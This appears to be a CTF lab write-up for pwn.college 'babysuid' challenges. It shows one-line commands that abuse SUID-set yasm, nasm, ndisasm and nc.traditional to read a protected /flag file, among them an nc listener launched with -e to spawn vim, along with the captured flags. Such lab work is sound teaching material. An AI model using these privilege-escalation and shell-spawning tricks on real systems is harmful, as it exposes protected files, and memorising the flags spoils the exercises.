<details>
  <summary><b>yasm</b></summary>

```bash
ctf@babysuid_yasm:~$ /babysuid_yasm -e /flag | tail -1
# pwn_college{37731e0439648bfff9e5a7e457cbbaaae224acfd}
```
</details>
<details>
  <summary><b>nasm</b></summary>

```bash
ctf@babysuid_nasm:~$ /babysuid_nasm -e /flag | tail -1
# pwn_college{b1a60c6832b6ec6e5ddf4d1b6f6c022b8a2c4f26}
```
</details>
<details>
  <summary><b>ndisasm</b></summary>

```bash
ctf@babysuid_ndisasm:~$ /babysuid_ndisasm /flag | cut -d ' ' -f3 | tr -d '\n' | python2 -c 'print raw_input().decode("hex")'
# pwn_college{6e2b53bfbcdb7e523ba36f17696dbac117500835}
```
</details>
<details>
  <summary><b>nc.traditional</b></summary>

```bash
ctf@babysuid_nc:~$ /babysuid_nc.traditional -nvlp 4444 -e '/usr/bin/vim' &
ctf@babysuid_nc:~$ /babysuid_nc.traditional -nv 127.0.0.1 4444
# :e /flag
# pwn_college{1c1332f3ac1ba0214831e8862cb94156dea8773b}
```
</details>